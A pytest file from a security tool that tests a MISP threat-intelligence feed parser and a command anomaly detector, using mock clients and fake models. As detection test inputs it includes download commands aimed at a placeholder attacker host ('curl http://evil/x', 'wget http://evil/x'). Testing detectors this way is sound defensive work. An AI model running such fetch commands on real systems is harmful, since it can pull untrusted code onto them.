"""Cover MISP feed, anomaly detector, and firewall backends."""

from __future__ import annotations

import asyncio
import json
import sys
import types

import pytest

try:
    import hishel  # noqa: F401
except ModuleNotFoundError:
    _fake_hishel = types.ModuleType("hishel")
    _fake_hishel.AsyncCacheClient = type("AsyncCacheClient", (), {})
    sys.modules["hishel"] = _fake_hishel

try:
    import tenacity  # noqa: F401
except ModuleNotFoundError:
    _fake_tenacity = types.ModuleType("tenacity")
    _fake_tenacity.retry = lambda *_args, **_kwargs: (lambda func: func)
    _fake_tenacity.retry_if_exception_type = lambda *_args, **_kwargs: None
    _fake_tenacity.retry_if_result = lambda *_args, **_kwargs: None
    _fake_tenacity.stop_after_attempt = lambda *_args, **_kwargs: None
    _fake_tenacity.wait_exponential = lambda *_args, **_kwargs: None
    _fake_tenacity.wait_fixed = lambda *_args, **_kwargs: None
    _fake_tenacity.before_sleep_log = lambda *_args, **_kwargs: None
    sys.modules["tenacity"] = _fake_tenacity

import cloudsentinel.anomaly as anomaly
import cloudsentinel.misp_feed as misp_module
from cloudsentinel.misp_feed import MISPFeed


def test_misp_feed(monkeypatch) -> None:
    feed = MISPFeed()
    asyncio.run(feed.start())
    asyncio.run(feed.stop())

    class FakeResp:
        def raise_for_status(self) -> None:
            return None

        def json(self) -> dict:
            return {
                "response": {
                    "Attribute": [
                        {"type": "ip-src", "value": "8.8.8.8"},
                        {"type": "ip-dst", "value": "1.1.1.1"},
                        {"type": "domain", "value": "evil.test"},
                        {"type": "url", "value": "http://evil.test/path"},
                        {"type": "md5", "value": "a" * 32},
                        {"type": "sha256", "value": "b" * 64},
                        {"type": "domain", "value": ""},
                    ]
                }
            }

    class FakeClient:
        def __init__(self) -> None:
            self.closed = False

        async def post(self, *_args: object, **_kwargs: object) -> FakeResp:
            return FakeResp()

        async def aclose(self) -> None:
            self.closed = True

    fake_client = FakeClient()
    feed._client = fake_client
    asyncio.run(feed.refresh())
    assert feed.is_malicious_ip("8.8.8.8")
    assert feed.is_malicious_domain("evil.test")
    assert feed.is_malicious_url("http://evil.test/path")
    assert feed.is_malicious_hash("A" * 32)
    assert feed.stats["ips"] == 2
    asyncio.run(feed.stop())
    assert fake_client.closed

    monkeypatch.setattr(misp_module.hishel, "AsyncCacheClient", lambda **_kwargs: FakeClient())
    started = MISPFeed(url="http://misp", api_key="key", refresh_seconds=3600)
    asyncio.run(started.start())
    asyncio.run(started.stop())

    monkeypatch.setattr(misp_module, "_misp_feed", None)
    assert misp_module.get_misp_feed() is not None


@pytest.mark.asyncio
async def test_anomaly_detector(tmp_path) -> None:
    detector = anomaly.CommandAnomalyDetector()
    result = detector.score("curl http://evil/x")
    assert result["heuristic_score"] > 0
    assert detector.stats["total_commands_analyzed"] == 1

    class FakeModel:
        def __init__(self) -> None:
            self.fitted = False
            self.prediction = -1

        def predict(self, _values: object) -> list[int]:
            return [self.prediction]

        def fit(self, _values: object) -> None:
            self.fitted = True

    detector._model = FakeModel()
    detector._model_ready = True
    for index in range(10):
        detector.score(f"echo {index}")
    trained = detector.score("wget http://evil/x")
    assert trained["ml_anomaly"] is True
    detector.train()
    assert detector._model.fitted
    detector.save(str(tmp_path / "model.json"))
    assert json.loads((tmp_path / "model.json").read_text())["total_commands"] > 0

    reloaded = anomaly.CommandAnomalyDetector(state_path=str(tmp_path / "model.json"))
    assert reloaded.stats["total_commands_analyzed"] > 0
    assert reloaded.stats["model_ready"] is False

    none_model = anomaly.CommandAnomalyDetector()
    none_model._model = None
    assert none_model.score("id")["model_ready"] is False
    none_model.train()

    too_few = anomaly.CommandAnomalyDetector()
    too_few._model = FakeModel()
    too_few.train()

    broken = anomaly.CommandAnomalyDetector()
    broken._model = FakeModel()
    broken._recent_commands.extend(["id"] * 10)

    def fail_fit(_values: object) -> None:
        raise RuntimeError("fit failed")

    broken._model.fit = fail_fit
    broken.train()


def test_anomaly_state_ignores_bad_files(tmp_path) -> None:
    detector = anomaly.CommandAnomalyDetector()
    detector.save()
    detector.load()

    bad = tmp_path / "bad.json"
    bad.write_text("{not json", encoding="utf-8")
    detector.load(str(bad))

    array = tmp_path / "array.json"
    array.write_text("[]", encoding="utf-8")
    detector.load(str(array))

    weird = tmp_path / "weird.json"
    weird.write_text(
        json.dumps({"total_commands": "x", "feature_names": []}),
        encoding="utf-8",
    )
    detector.load(str(weird))
    assert detector.stats["total_commands_analyzed"] == 0


def test_anomaly_state_saves_and_survives_predict_errors(tmp_path) -> None:
    state = tmp_path / "model.json"
    detector = anomaly.CommandAnomalyDetector(state_path=str(state))
    for _ in range(10):
        detector.score("id")
    assert json.loads(state.read_text())["total_commands"] == 10

    class FailingModel:
        def fit(self, _values: object) -> None:
            return None

        def predict(self, _values: object) -> list[int]:
            raise RuntimeError("predict failed")

    detector._model = FailingModel()
    detector._model_ready = True
    for _ in range(40):
        detector.score("id")
    assert detector.score("id")["ml_anomaly"] is False


def test_anomaly_without_sklearn(monkeypatch) -> None:
    import builtins

    real_import = builtins.__import__

    def fake_import(name: str, *args: object, **kwargs: object):
        if name.startswith("sklearn"):
            raise ImportError("no sklearn")
        return real_import(name, *args, **kwargs)

    monkeypatch.setattr(builtins, "__import__", fake_import)
    detector = anomaly.CommandAnomalyDetector()
    assert detector._model is None


